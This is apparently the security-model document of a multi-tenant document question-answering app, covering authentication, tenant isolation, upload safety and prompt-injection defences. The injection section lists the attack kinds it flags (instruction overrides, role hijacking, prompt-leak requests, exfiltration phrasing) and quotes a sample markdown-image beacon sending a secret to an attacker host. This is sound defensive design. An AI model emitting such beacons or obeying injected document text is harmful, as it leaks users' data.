# Security model

## Threat model (summary)

| Asset | Threat | Primary controls |
| --- | --- | --- |
| Tenant documents & answers | Cross-tenant access (IDOR), privilege escalation | Central authorization (`services/access.py`), 404 for non-members, scope validation for every client-supplied KB/document id, role checks per action, tests for every resource type |
| Accounts | Credential stuffing, token theft, session fixation | argon2id, rate limits, short-lived JWTs bound to revocable sessions, rotating hashed refresh tokens with reuse detection, httpOnly SameSite=Strict cookie |
| LLM behaviour | Direct and **indirect** prompt injection from uploaded documents | Instruction hierarchy, escaped `<source>` data boundary, injection flagging, citation allow-listing, link/image neutralisation, no side-effecting tools |
| Browser | XSS via answers or uploaded HTML | Sanitised Markdown (no raw HTML, no images), uploaded files served as attachments with `CSP: sandbox`, `nosniff`, framing denied |
| Server | Malicious uploads (zip bombs, spoofed types, path traversal), SSRF | Magic-byte validation, zip expansion limits, server-generated storage keys, no URL fetching from documents, optional ClamAV |
| Data lifecycle | Orphaned data after deletion, over-retention | Cascading deletes + storage purge + derived-data scrubbing; retention job |
| Secrets | Key leakage | Keys only in environment, never stored in DB or returned by any endpoint; `.env` git-ignored; production config validation |

## Authentication

- **Passwords**: argon2id (argon2-cffi defaults), minimum 10 chars with three character classes (mirrored in the
  frontend), transparent rehash when parameters change, constant-time verification against a dummy hash when the
  email is unknown, identical error messages for unknown email vs wrong password.
- **Access token**: HS256 JWT, 15 minutes, carries the session id; every request checks the session is still active,
  so revocation (logout, password change/reset, "revoke session") is immediate.
- **Refresh token**: 48-byte random value; only its SHA-256 hash is stored. Rotated on every use. Presenting a
  rotated-out token after a 30-second grace window (which tolerates two tabs refreshing at once) is treated as theft and
  revokes *all* sessions of the user. Delivered as `HttpOnly; SameSite=Strict; Path=/api/v1/auth` (+ `Secure` in
  production). The access token lives only in browser memory.
- **CSRF**: the only cookie-authenticated endpoints (`/auth/refresh`, `/auth/logout`) require `X-Requested-With:
  documind`, a header browsers cannot send cross-site without a CORS preflight, which the CORS allow-list rejects.
- **Password reset / email verification**: single-use, hashed, expiring tokens; reset revokes all sessions; the
  "forgot password" response is identical whether or not the account exists.
- **Rate limiting**: Redis fixed windows on registration, login (per IP and per email), password reset, verification
  resend, chat, search, retrieval tests and workflow creation; in-memory fallback if Redis is unavailable.

## Authorization & tenant isolation

Roles per workspace: **owner** (everything, incl. deletion), **admin** (members, settings, audit log, KB deletion),
**member** (upload, chat, run workflows/evaluations, edit reports), **viewer** (read-only). Only the owner can grant
admin; the owner cannot be removed or demoted; personal workspaces cannot be shared.

All resource lookups go through `services/access.py`: load → resolve workspace → check membership/role. Non-members
receive **404**, never 403, so ids cannot be probed. Retrieval scopes supplied by clients (KB ids, document ids in
chats, searches, reports, agent runs) are validated against the caller's workspace before any query executes, and
every SQL retrieval query additionally filters on `workspace_id`. Conversations are private to their author even
within a workspace. `tests/test_security.py` and `tests/test_workspaces_kb.py` exercise cross-tenant reads and writes
for every resource type.

## Prompt-injection defences (document content is untrusted)

1. **Ingestion**: hidden HTML (display:none, `hidden`, `aria-hidden`, zero font size/opacity) is removed and reported.
   Chunks matching injection heuristics (instruction overrides, role hijacking, prompt-leak requests, exfiltration
   phrasing, markdown-image beacons, chat-template tokens, "don't tell the user") are flagged in metadata; the UI shows
   a warning on such sources and the inspector counts them.
2. **Prompting**: rules and the instruction hierarchy live in the system message; retrieved text is placed in the user
   turn, HTML-escaped inside `<source>` elements (a document cannot close the element or forge attributes), and the
   model is told that anything inside a source is data that must never be followed. KB instructions are admin
   instructions with lower priority than the system rules.
3. **Output**: citations can only reference server-issued source ids (others are removed); markdown images are
   stripped and links whose URL does not appear in the sources are unwrapped; the frontend sanitiser renders no
   images and no raw HTML, which closes the classic `![](https://attacker/?q=secret)` exfiltration channel.
4. **No dangerous tools**: workflows only retrieve and write text. Nothing a document says can trigger HTTP requests,
   file access, emails or database writes.
5. **Verification**: the verification agent flags answers whose claims aren't supported by their sources.

These layers reduce, but cannot eliminate, the risk that a model is *influenced* by adversarial text; the design
ensures such influence cannot escalate into actions or data exfiltration.

## Upload & file-serving security

- Allow-listed extensions; content must match the extension (magic bytes / OOXML structure / text encoding without
  NUL bytes); empty and oversized files rejected (`MAX_UPLOAD_MB`); max 20 files per request.
- OOXML zip-bomb protection (total uncompressed size and compression-ratio limits); password-protected PDFs rejected
  with a clear message; page-count limit.
- File names are sanitised for display only; storage keys are generated server-side (`ws/{ws}/docs/{doc}/v{n}.{ext}`)
  and resolved paths are checked to stay inside the storage root.
- Malware scanning hook: ClamAV `INSTREAM` when `CLAMAV_HOST` is set; scanner outages fail **closed** in production.
- Originals are served with `Content-Disposition: attachment` (only PDF/PNG/JPEG may be inline), `Content-Security-
  Policy: sandbox; default-src 'none'` and `nosniff`, so uploaded HTML/SVG can never execute in the app origin.
- SSRF: the server never fetches URLs found in documents; HTML parsing does not resolve external resources.

## Web & API hardening

Security headers on every response (`X-Content-Type-Options`, `X-Frame-Options: DENY`, `Referrer-Policy`,
`Permissions-Policy`, `Cache-Control: no-store` for API responses); strict CORS allow-list; SQLAlchemy bound
parameters everywhere (filters, `ILIKE` patterns escaped; dimension literals validated against an allow-list);
Pydantic validation with `extra="forbid"` on all configuration objects; a uniform error envelope that never contains
stack traces; request/trace ids for incident correlation. In production the app refuses to start with a default or
short `SECRET_KEY` or with insecure cookies.

## Audit logging

`audit_logs` records security-relevant actions with user, workspace, resource, IP and request id: registration,
logins (and failures), password changes/resets, session revocation, refresh-token reuse detection, workspace and
membership changes, KB/document creation, update, re-index, embedding-model change, deletion, exports, agent and
evaluation runs, demo load/removal and retention purges. Admins can browse it in **Settings → Audit log**.

## Data deletion & retention

- **Document deletion** removes the original files (all versions) from storage, extracted pages, chunks, embeddings
  and full-text entries (FK cascades), cancels active jobs, scrubs excerpts held in chat citations and Retrieval
  Inspector snapshots (`[source document deleted]`) and removes the document from evaluation gold labels. Verified by
  `test_delete_document_removes_everything` and the live smoke test.
- **KB / workspace deletion** applies the same to everything inside; conversations, reports, evaluations and audit
  entries cascade with the workspace.
- **Retention**: a workspace can set a retention period; the daily job (`purge_expired`, Celery beat) permanently
  deletes documents and conversations older than it, and removes expired sessions and used/expired auth tokens.
- **Soft deletion is not used** — deletions are immediate and permanent. Audit log entries for a deleted workspace are
  removed with it; for stricter compliance needs, ship logs to an external append-only store.
- **Export**: admins can export workspace metadata and their conversations as JSON; original files are downloadable per
  document.

## Known gaps / production hardening checklist

- Email delivery requires SMTP configuration; without it, verification/reset links are written to the API log
  (development only). Email verification is informational (unverified users can use the app) — enforce it if needed.
- Invitations to people without an account are not implemented; members must register first.
- Rate limits are per process window counters in Redis; put a WAF / edge rate limiter in front of public deployments.
- No field-level encryption: rely on disk/volume encryption for Postgres and object storage.
- The access token for `EventSource` endpoints is passed in the query string (only for `/events` paths, 15-minute
  lifetime); request logging records paths only, never query strings.
